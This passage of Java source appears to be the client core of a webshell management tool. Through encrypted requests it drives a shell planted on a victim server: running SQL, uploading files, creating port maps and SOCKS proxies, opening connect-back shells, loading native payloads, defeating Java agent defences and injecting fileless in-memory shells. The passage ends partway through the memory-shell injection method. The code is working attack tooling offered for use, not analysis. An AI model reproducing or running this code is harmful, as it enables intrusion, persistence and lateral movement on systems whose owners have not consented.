    @Override // com.feishu.client.core.IShellService
    public JSONObject execSQL(String type, String host, String port, String user, String pass, String database, String sql) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("type", type);
        params.put("host", host);
        params.put(AppConstants.FIELD_PORT, port);
        params.put("user", user);
        params.put("pass", pass);
        params.put("database", database);
        params.put("sql", sql);
        JSONObject result = parseCommonAction("Database", params);
        this.offlineHelper.addRecord(this.effectShellEntity.getString("url"), params, result);
        return result;
    }

    /**
     * 上传 uploadFile 相关数据或状态。
     *
     * @param remotePath remotePath 参数
     * @param fileContent fileContent 参数
     * @param useBlock useBlock 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject uploadFile(String remotePath, byte[] fileContent, boolean useBlock) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        JSONObject result = null;
        if (!useBlock) {
            params.put("mode", AppConstants.ACTION_CREATE);
            params.put("path", remotePath);
            params.put("content", Base64.getEncoder().encodeToString(fileContent));
            result = parseCommonAction("FileOperation", params);
        } else {
            List<byte[]> blocks = Utils.splitBytes(fileContent, BUFFSIZE);
            for (int i = 0; i < blocks.size(); i++) {
                if (i == 0) {
                    params.put("mode", AppConstants.ACTION_CREATE);
                } else {
                    params.put("mode", "append");
                }
                params.put("path", remotePath);
                params.put("content", Base64.getEncoder().encodeToString(blocks.get(i)));
                byte[] data = Utils.getData(this.cryptor, "FileOperation", params, this.currentType);
                Map<String, Object> resultObj = Utils.requestAndParse(this.currentUrl, this.currentHeaders, data, this.compareMode, this.beginIndex, this.endIndex, this.prefixBytes, this.suffixBytes);
                byte[] resData = (byte[]) resultObj.get("data");
                String resultTxt = new String(this.cryptor.decrypt(resData));
                result = new JSONObject(resultTxt);
                for (String key : result.keySet()) {
                    result.put(key, new String(Base64.getDecoder().decode(result.getString(key)), "UTF-8"));
                }
            }
        }
        return result;
    }

    /**
     * 上传 uploadFile 相关数据或状态。
     *
     * @param remotePath remotePath 参数
     * @param fileContent fileContent 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject uploadFile(String remotePath, byte[] fileContent) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("mode", AppConstants.ACTION_CREATE);
        params.put("path", remotePath);
        params.put("content", Base64.getEncoder().encodeToString(fileContent));
        byte[] data = Utils.getData(this.cryptor, "FileOperation", params, this.currentType);
        Map<String, Object> resultObj = Utils.requestAndParse(this.currentUrl, this.currentHeaders, data, this.compareMode, this.beginIndex, this.endIndex, this.prefixBytes, this.suffixBytes);
        byte[] resData = (byte[]) resultObj.get("data");
        String resultTxt = new String(this.cryptor.decrypt(resData));
        JSONObject result = new JSONObject(resultTxt);
        for (String key : result.keySet()) {
            result.put(key, new String(Base64.getDecoder().decode(result.getString(key)), "UTF-8"));
        }
        return result;
    }

    /**
     * 处理 appendFile 业务逻辑。
     *
     * @param remotePath remotePath 参数
     * @param fileContent fileContent 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject appendFile(String remotePath, byte[] fileContent) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("mode", "append");
        params.put("path", remotePath);
        params.put("content", Base64.getEncoder().encodeToString(fileContent));
        byte[] data = Utils.getData(this.cryptor, "FileOperation", params, this.currentType);
        Map<String, Object> resultObj = Utils.requestAndParse(this.currentUrl, this.currentHeaders, data, this.compareMode, this.beginIndex, this.endIndex, this.prefixBytes, this.suffixBytes);
        byte[] resData = (byte[]) resultObj.get("data");
        String resultTxt = new String(this.cryptor.decrypt(resData));
        JSONObject result = new JSONObject(resultTxt);
        for (String key : result.keySet()) {
            result.put(key, new String(Base64.getDecoder().decode(result.getString(key)), "UTF-8"));
        }
        return result;
    }

    /**
     * 上传 uploadFilePart 相关数据或状态。
     *
     * @param remotePath remotePath 参数
     * @param fileContent fileContent 参数
     * @param blockIndex blockIndex 参数
     * @param blockSize blockSize 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject uploadFilePart(String remotePath, byte[] fileContent, long blockIndex, long blockSize) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("mode", "update");
        params.put("path", remotePath);
        params.put("blockIndex", blockIndex + "");
        params.put("blockSize", blockSize + "");
        params.put("content", Base64.getEncoder().encodeToString(fileContent));
        JSONObject result = parseCommonAction("FileOperation", params);
        return result;
    }

    /**
     * 处理 downFilePart 业务逻辑。
     *
     * @param remotePath remotePath 参数
     * @param blockIndex blockIndex 参数
     * @param blockSize blockSize 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject downFilePart(String remotePath, long blockIndex, long blockSize) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("mode", "downloadPart");
        params.put("path", remotePath);
        params.put("blockIndex", blockIndex + "");
        params.put("blockSize", blockSize + "");
        JSONObject result = parseCommonAction("FileOperation", params);
        return result;
    }

    /**
     * 检查 checkClassExist 相关数据或状态。
     *
     * @param className className 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public boolean checkClassExist(String className) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "checkClassExist");
        params.put("className", className);
        JSONObject result = parseCommonAction("Utils", params);
        if (result.getString("status").equals("success")) {
            return result.getBoolean("msg");
        }
        throw new Exception(result.getString("msg"));
    }

    /**
     * 创建 createRemotePortMap 相关数据或状态。
     *
     * @param targetIP targetIP 参数
     * @param targetPort targetPort 参数
     * @param remoteIP remoteIP 参数
     * @param remotePort remotePort 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject createRemotePortMap(String targetIP, String targetPort, String remoteIP, String remotePort) throws Exception {
        JSONObject result;
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "createRemote");
        params.put("targetIP", targetIP);
        params.put("targetPort", targetPort);
        params.put("remoteIP", remoteIP);
        params.put("remotePort", remotePort);
        if (this.effectType.equals("php")) {
            String oldAcceptEncoding = "";
            if (this.currentHeaders.containsKey("Accept-Encoding")) {
                oldAcceptEncoding = this.currentHeaders.get("Accept-Encoding");
            }
            this.currentHeaders.put("Accept-Encoding", "identity");
            try {
                try {
                    result = parseCommonAction("PortMap", params);
                    if (!oldAcceptEncoding.equals("")) {
                        this.currentHeaders.put("Accept-Encoding", oldAcceptEncoding);
                    } else {
                        this.currentHeaders.remove("Accept-Encoding");
                    }
                } catch (Exception e) {
                    result = new JSONObject();
                    result.put("status", "success");
                    result.put("msg", "ok");
                    if (!oldAcceptEncoding.equals("")) {
                        this.currentHeaders.put("Accept-Encoding", oldAcceptEncoding);
                    } else {
                        this.currentHeaders.remove("Accept-Encoding");
                    }
                }
            } catch (Throwable th) {
                if (!oldAcceptEncoding.equals("")) {
                    this.currentHeaders.put("Accept-Encoding", oldAcceptEncoding);
                } else {
                    this.currentHeaders.remove("Accept-Encoding");
                }
                throw th;
            }
        } else {
            result = parseCommonAction("PortMap", params);
        }
        return result;
    }

    /**
     * 创建 createRemoteSocks 相关数据或状态。
     *
     * @param targetIP targetIP 参数
     * @param targetPort targetPort 参数
     * @param remoteIP remoteIP 参数
     * @param remotePort remotePort 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject createRemoteSocks(String targetIP, String targetPort, String remoteIP, String remotePort) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "createRemote");
        params.put("targetIP", targetIP);
        params.put("targetPort", targetPort);
        params.put("remoteIP", remoteIP);
        params.put("remotePort", remotePort);
        JSONObject result = parseCommonAction("PortMap", params);
        return result;
    }

    /**
     * 创建 createVPSSocks 相关数据或状态。
     *
     * @param remoteIP remoteIP 参数
     * @param remotePort remotePort 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject createVPSSocks(String remoteIP, String remotePort) throws Exception {
        JSONObject result;
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", AppConstants.ACTION_CREATE);
        params.put("remoteIP", remoteIP);
        params.put("remotePort", remotePort);
        if (this.effectType.equals("php")) {
            String oldAcceptEncoding = "";
            if (this.currentHeaders.containsKey("Accept-Encoding")) {
                oldAcceptEncoding = this.currentHeaders.get("Accept-Encoding");
            }
            this.currentHeaders.put("Accept-Encoding", "identity");
            try {
                try {
                    result = parseCommonAction("RemoteSocksProxy", params);
                    if (!oldAcceptEncoding.equals("")) {
                        this.currentHeaders.put("Accept-Encoding", oldAcceptEncoding);
                    } else {
                        this.currentHeaders.remove("Accept-Encoding");
                    }
                } catch (Exception e) {
                    result = new JSONObject();
                    result.put("status", "success");
                    result.put("msg", "ok");
                    if (!oldAcceptEncoding.equals("")) {
                        this.currentHeaders.put("Accept-Encoding", oldAcceptEncoding);
                    } else {
                        this.currentHeaders.remove("Accept-Encoding");
                    }
                }
            } catch (Throwable th) {
                if (!oldAcceptEncoding.equals("")) {
                    this.currentHeaders.put("Accept-Encoding", oldAcceptEncoding);
                } else {
                    this.currentHeaders.remove("Accept-Encoding");
                }
                throw th;
            }
        } else {
            result = parseCommonAction("RemoteSocksProxy", params);
        }
        return result;
    }

    /**
     * 停止 stopVPSSocks 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject stopVPSSocks() throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "stop");
        JSONObject result = parseCommonAction("RemoteSocksProxy", params);
        return result;
    }

    /**
     * 创建 createPortMap 相关数据或状态。
     *
     * @param targetIP targetIP 参数
     * @param targetPort targetPort 参数
     * @param socketHash socketHash 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject createPortMap(String targetIP, String targetPort, String socketHash) throws Exception {
        JSONObject result;
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "createLocal");
        params.put("targetIP", targetIP);
        params.put("targetPort", targetPort);
        params.put("socketHash", socketHash);
        if (this.effectType.equals("php")) {
            String oldAcceptEncoding = "";
            if (this.currentHeaders.containsKey("Accept-Encoding")) {
                oldAcceptEncoding = this.currentHeaders.get("Accept-Encoding");
            }
            this.currentHeaders.put("Accept-Encoding", "identity");
            try {
                try {
                    result = parseCommonAction("PortMap", params);
                    if (!oldAcceptEncoding.equals("")) {
                        this.currentHeaders.put("Accept-Encoding", oldAcceptEncoding);
                    } else {
                        this.currentHeaders.remove("Accept-Encoding");
                    }
                } catch (Exception e) {
                    result = new JSONObject();
                    result.put("status", "success");
                    result.put("msg", "ok");
                    if (!oldAcceptEncoding.equals("")) {
                        this.currentHeaders.put("Accept-Encoding", oldAcceptEncoding);
                    } else {
                        this.currentHeaders.remove("Accept-Encoding");
                    }
                }
            } catch (Throwable th) {
                if (!oldAcceptEncoding.equals("")) {
                    this.currentHeaders.put("Accept-Encoding", oldAcceptEncoding);
                } else {
                    this.currentHeaders.remove("Accept-Encoding");
                }
                throw th;
            }
        } else {
            result = parseCommonAction("PortMap", params);
        }
        return result;
    }

    /**
     * 读取 readPortMapData 相关数据或状态。
     *
     * @param targetIP targetIP 参数
     * @param targetPort targetPort 参数
     * @param socketHash socketHash 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject readPortMapData(String targetIP, String targetPort, String socketHash) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "read");
        params.put("targetIP", targetIP);
        params.put("targetPort", targetPort);
        params.put("socketHash", socketHash);
        JSONObject result = parseCommonAction("PortMap", params);
        return result;
    }

    /**
     * 写入 writePortMapData 相关数据或状态。
     *
     * @param proxyData proxyData 参数
     * @param targetIP targetIP 参数
     * @param targetPort targetPort 参数
     * @param socketHash socketHash 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject writePortMapData(byte[] proxyData, String targetIP, String targetPort, String socketHash) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "write");
        params.put("targetIP", targetIP);
        params.put("targetPort", targetPort);
        params.put("socketHash", socketHash);
        if (this.currentType.equals("php")) {
            params.put("remoteIP", "");
            params.put("remotePort", "");
        }
        params.put("extraData", Base64.getEncoder().encodeToString(proxyData));
        JSONObject result = parseCommonAction("PortMap", params);
        return result;
    }

    /**
     * 关闭 closeLocalPortMap 相关数据或状态。
     *
     * @param targetIP targetIP 参数
     * @param targetPort targetPort 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject closeLocalPortMap(String targetIP, String targetPort) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "closeLocal");
        params.put("targetIP", targetIP);
        params.put("targetPort", targetPort);
        byte[] data = Utils.getData(this.cryptor, "PortMap", params, this.currentType);
        Map<String, Object> resultObj = Utils.requestAndParse(this.currentUrl, this.currentHeaders, data, this.compareMode, this.beginIndex, this.endIndex, this.prefixBytes, this.suffixBytes);
        byte[] resData = (byte[]) resultObj.get("data");
        String resultTxt = new String(this.cryptor.decrypt(resData));
        JSONObject result = new JSONObject(resultTxt);
        return result;
    }

    /**
     * 关闭 closeLocalPortMapWorker 相关数据或状态。
     *
     * @param socketHash socketHash 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public boolean closeLocalPortMapWorker(String socketHash) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "closeLocalWorker");
        params.put("socketHash", socketHash);
        byte[] data = Utils.getData(this.cryptor, "PortMap", params, this.currentType);
        Map<String, String> resHeader = (Map) Utils.requestAndParse(this.currentUrl, this.currentHeaders, data, this.compareMode, this.beginIndex, this.endIndex, this.prefixBytes, this.suffixBytes).get("header");
        if (resHeader.get("status").equals("200")) {
            return true;
        }
        return false;
    }

    /**
     * 关闭 closeRemotePortMap 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public boolean closeRemotePortMap() throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "closeRemote");
        JSONObject result = parseCommonAction("PortMap", params);
        if (result.getString("status").equals("success")) {
            return true;
        }
        return false;
    }

    /**
     * 读取 readProxyData 相关数据或状态。
     *
     * @param socketHash socketHash 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject readProxyData(String socketHash) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "read");
        params.put("socketHash", socketHash);
        JSONObject result = parseCommonAction("SocksProxy", params);
        return result;
    }

    /**
     * 写入 writeProxyData 相关数据或状态。
     *
     * @param proxyData proxyData 参数
     * @param socketHash socketHash 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject writeProxyData(byte[] proxyData, String socketHash) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "write");
        params.put("socketHash", socketHash);
        params.put("extraData", Base64.getEncoder().encodeToString(proxyData));
        JSONObject result = parseCommonAction("SocksProxy", params);
        return result;
    }

    /**
     * 处理 clearProxy 业务逻辑。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject clearProxy() throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "clear");
        JSONObject result = parseCommonAction("SocksProxy", params);
        return result;
    }

    /**
     * 关闭 closeProxy 相关数据或状态。
     *
     * @param socketHash socketHash 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject closeProxy(String socketHash) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "close");
        params.put("socketHash", socketHash);
        JSONObject result = parseCommonAction("SocksProxy", params);
        return result;
    }

    /**
     * 打开 openProxy 相关数据或状态。
     *
     * @param targetIp targetIp 参数
     * @param targetPort targetPort 参数
     * @param socketHash socketHash 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject openProxy(String targetIp, String targetPort, String socketHash) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", AppConstants.ACTION_CREATE);
        params.put("targetIP", targetIp);
        params.put("targetPort", targetPort);
        params.put("socketHash", socketHash);
        JSONObject result = parseCommonAction("SocksProxy", params);
        return result;
    }

    /**
     * 打开 openProxyAsyc 相关数据或状态。
     *
     * @param targetIp targetIp 参数
     * @param targetPort targetPort 参数
     * @param socketHash socketHash 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject openProxyAsyc(String targetIp, String targetPort, String socketHash) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", AppConstants.ACTION_CREATE);
        params.put("targetIP", targetIp);
        params.put("targetPort", targetPort);
        params.put("socketHash", socketHash);
        Runnable backgroundRunner = () -> {
            try {
                parseCommonAction("SocksProxy", params);
            } catch (Exception e) {
            }
        };
        new Thread(backgroundRunner).start();
        JSONObject result = new JSONObject();
        result.put("status", "success");
        result.put("msg", "ok");
        return result;
    }

    /**
     * 初始化 initBodySignature 相关数据或状态。
     *
     * @param resData resData 参数
     * @param beginIndex beginIndex 参数
     * @param endIndex endIndex 参数
     */
    private void initBodySignature(byte[] resData, int beginIndex, int endIndex) {
        if (beginIndex == -1 || endIndex == -1) {
            return;
        }
        int head = beginIndex - 20;
        int head2 = head > 0 ? head : 0;
        this.prefixBytes = Arrays.copyOfRange(resData, head2, beginIndex);
        int tail = resData.length - endIndex;
        this.suffixBytes = Arrays.copyOfRange(resData, resData.length - endIndex, (resData.length - endIndex) + (tail > 20 ? 20 : tail));
        if (Utils.indexOf(resData, this.prefixBytes) != head2 || Utils.indexOf(resData, this.suffixBytes) != resData.length - endIndex) {
            this.prefixBytes = null;
            this.suffixBytes = null;
        }
    }

    /**
     * 处理 echo 业务逻辑。
     *
     * @param content content 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject echo(String content) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("content", content);
        byte[] data = Utils.getData(this.cryptor, "Echo", params, this.effectType);
        Map<String, Object> resultObj = doRequestAndParse(data);
        Map<String, String> responseHeader = (Map) resultObj.get("header");
        JSONObject expectedSuccessObj = new JSONObject();
        expectedSuccessObj.put("status", Base64.getEncoder().encodeToString("success".getBytes()));
        expectedSuccessObj.put("msg", Base64.getEncoder().encodeToString(content.getBytes()));
        expectedSuccessObj.toString();
        String expectedSuccessBody = String.format("{\"status\":\"%s\",\"msg\":\"%s\"}", Base64.getEncoder().encodeToString("success".getBytes()), Base64.getEncoder().encodeToString(content.getBytes()));
        byte[] expectedSuccessBodyBytes = this.cryptor.encrypt(expectedSuccessBody.getBytes());
        byte[] resData = (byte[]) resultObj.get("data");
        this.beginIndex = Utils.indexOf(resData, expectedSuccessBodyBytes);
        this.endIndex = resData.length - (this.beginIndex + expectedSuccessBodyBytes.length);
        this.endIndex = this.beginIndex == -1 ? -1 : this.endIndex;
        if (this.beginIndex > 0 || this.endIndex > 0) {
            this.compareMode = Constants.COMPARE_MODE_NUM;
            initBodySignature(resData, this.beginIndex, this.endIndex);
            resData = Arrays.copyOfRange(resData, this.beginIndex, resData.length - this.endIndex);
        }
        String resultTxt = "";
        try {
            if (this.effectType.equals("native")) {
                resultTxt = new String(this.cryptor.decryptCompatible(resData));
            } else {
                resultTxt = new String(this.cryptor.decrypt(resData));
            }
        } catch (InvocationTargetException e) {
            if (e.getTargetException() instanceof IllegalBlockSizeException) {
                throw new DecryptException(responseHeader.get("status"), new String(resData));
            }
        } catch (Exception e2) {
            e2.printStackTrace();
        } catch (Throwable t) {
            t.printStackTrace();
        }
        try {
            JSONObject result = new JSONObject(resultTxt);
            for (String key : result.keySet()) {
                result.put(key, new String(Base64.getDecoder().decode(result.getString(key)), "UTF-8"));
            }
            return result;
        } catch (Exception e3) {
            throw new DecryptException(responseHeader.get("status"), new String(resData));
        }
    }

    /**
     * 获取 getBasicInfo 相关数据或状态。
     *
     * @param whatever whatever 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject getBasicInfo(String whatever) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("whatever", whatever);
        JSONObject result = parseCommonAction("BasicInfo", params);
        this.offlineHelper.addRecord(this.effectShellEntity.getString("url"), null, result);
        return result;
    }

    /**
     * 处理 showErrorMessage 业务逻辑。
     *
     * @param title title 参数
     * @param msg msg 参数
     */
    private void showErrorMessage(String title, String msg) {
        Alert alert = new Alert(Alert.AlertType.ERROR);
        Window window = alert.getDialogPane().getScene().getWindow();
        window.setOnCloseRequest(event -> {
            window.hide();
        });
        alert.setTitle(title);
        alert.setHeaderText("");
        alert.setContentText(msg);
        alert.show();
    }

    /**
     * 处理 keepAlive 业务逻辑。
     *
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public void keepAlive() throws Exception {
        while (true) {
            try {
                Thread.sleep((new Random().nextInt(5) + 5) * 60 * AppConstants.MILLISECONDS_PER_SECOND);
                int randomStringLength = new SecureRandom().nextInt(3000);
                echo(Utils.getRandomString(randomStringLength));
            } catch (Exception e) {
                if (e instanceof InterruptedException) {
                    return;
                }
                Platform.runLater(() -> {
                    showErrorMessage("提示", "由于您长时间未操作，当前连接会话已超时，请重新打开该网站。");
                });
                return;
            }
        }
    }

    /**
     * 建立连接 connectBack 相关数据或状态。
     *
     * @param type type 参数
     * @param ip ip 参数
     * @param port port 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject connectBack(String type, String ip, String port) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("type", type);
        params.put("ip", ip);
        params.put(AppConstants.FIELD_PORT, port);
        JSONObject result = parseCommonAction("ConnectBack", params);
        return result;
    }

    /**
     * 加载 loadNativeLibrary 相关数据或状态。
     *
     * @param libraryPath libraryPath 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject loadNativeLibrary(String libraryPath) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "load");
        params.put("whatever", Utils.getWhatever());
        params.put("libraryPath", libraryPath);
        byte[] data = Utils.getData(this.currentKey, this.encryptType, "LoadNativeLibrary", params, this.currentType);
        Map<String, Object> resultObj = Utils.requestAndParse(this.currentUrl, this.currentHeaders, data, this.compareMode, this.beginIndex, this.endIndex, this.prefixBytes, this.suffixBytes);
        byte[] resData = (byte[]) resultObj.get("data");
        String resultTxt = new String(Crypt.Decrypt(resData, this.currentKey, this.encryptType, this.currentType));
        JSONObject result = new JSONObject(resultTxt);
        for (String key : result.keySet()) {
            result.put(key, new String(Base64.getDecoder().decode(result.getString(key)), "UTF-8"));
        }
        return result;
    }

    /**
     * 执行 executePayload 相关数据或状态。
     *
     * @param uploadLibPath uploadLibPath 参数
     * @param payload payload 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject executePayload(String uploadLibPath, String payload) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "execute");
        params.put("whatever", Utils.getWhatever());
        params.put("uploadLibPath", uploadLibPath);
        params.put("payload", payload);
        JSONObject result = parseCommonAction("LoadNativeLibrary", params);
        return result;
    }

    /**
     * 加载 loadLibraryAndexecutePayload 相关数据或状态。
     *
     * @param fileContent fileContent 参数
     * @param payload payload 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject loadLibraryAndexecutePayload(String fileContent, String payload) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "execute");
        params.put("whatever", Utils.getWhatever());
        params.put("fileContent", fileContent);
        params.put("payload", payload);
        JSONObject result = parseCommonAction("LoadNativeLibrary", params);
        return result;
    }

    /**
     * 加载 loadLibraryAndfreeFile 相关数据或状态。
     *
     * @param fileContent fileContent 参数
     * @param filePath filePath 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject loadLibraryAndfreeFile(String fileContent, String filePath) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "freeFile");
        params.put("whatever", Utils.getWhatever());
        params.put("fileContent", fileContent);
        params.put("filePath", filePath);
        JSONObject result = parseCommonAction("LoadNativeLibrary", params);
        return result;
    }

    /**
     * 处理 freeFile 业务逻辑。
     *
     * @param uploadLibPath uploadLibPath 参数
     * @param filePath filePath 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject freeFile(String uploadLibPath, String filePath) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "freeFile");
        params.put("whatever", Utils.getWhatever());
        params.put("uploadLibPath", uploadLibPath);
        params.put("filePath", filePath);
        JSONObject result = parseCommonAction("LoadNativeLibrary", params);
        return result;
    }

    /**
     * 加载 loadLibraryAndAntiAgent 相关数据或状态。
     *
     * @param fileContent fileContent 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject loadLibraryAndAntiAgent(String fileContent) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "antiAgent");
        params.put("whatever", Utils.getWhatever());
        params.put("fileContent", fileContent);
        JSONObject result = parseCommonAction("LoadNativeLibrary", params);
        return result;
    }

    /**
     * 处理 antiAgent 业务逻辑。
     *
     * @param uploadLibPath uploadLibPath 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject antiAgent(String uploadLibPath) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "antiAgent");
        params.put("whatever", Utils.getWhatever());
        params.put("uploadLibPath", uploadLibPath);
        JSONObject result = parseCommonAction("LoadNativeLibrary", params);
        return result;
    }

    /**
     * 加载 loadLibraryAndtest 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject loadLibraryAndtest() throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "test");
        params.put("whatever", Utils.getWhatever());
        JSONObject result = parseCommonAction("LoadNativeLibrary", params);
        return result;
    }

    /**
     * 获取 getMemShellTargetClass 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject getMemShellTargetClass() throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", AppConstants.GETTER_PREFIX);
        JSONObject result = parseCommonAction("MemShell", params);
        return result;
    }

    /**
     * 处理 injectAgentNoFileMemShell 业务逻辑。
     *
     * @param className className 参数
     * @param classBody classBody 参数
     * @param isAntiAgent isAntiAgent 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject injectAgentNoFileMemShell(String className, String classBody, boolean isAntiAgent) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "injectAgentNoFile");
        params.put("className", className);
        params.put("classBody", classBody);
        params.put("antiAgent", isAntiAgent + "");
        JSONObject result = parseCommonAction("MemShell", params);
        return result;
    }

    /**
     * 处理 injectAgentMemShell 业务逻辑。
     *
     * @param libPath libPath 参数
     * @param path path 参数
     * @param password password 参数
     * @param isAntiAgent isAntiAgent 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    @Override // com.feishu.client.core.IShellService
    public JSONObject injectAgentMemShell(String libPath, String path, String password, boolean isAntiAgent) throws Exception {
        Map<String, String> params = new LinkedHashMap<>();
        params.put("action", "injectAgent");
        params.put("libPath", libPath);
        params.put("path", path);
        String sourceCode = String.format(Constants.JAVA_CODE_TEMPLATE_SHORT, this.cryptor.getTransProtocol("jsp").getDecode());
        byte[] payload = Utils.getClassFromSourceCode(sourceCode);
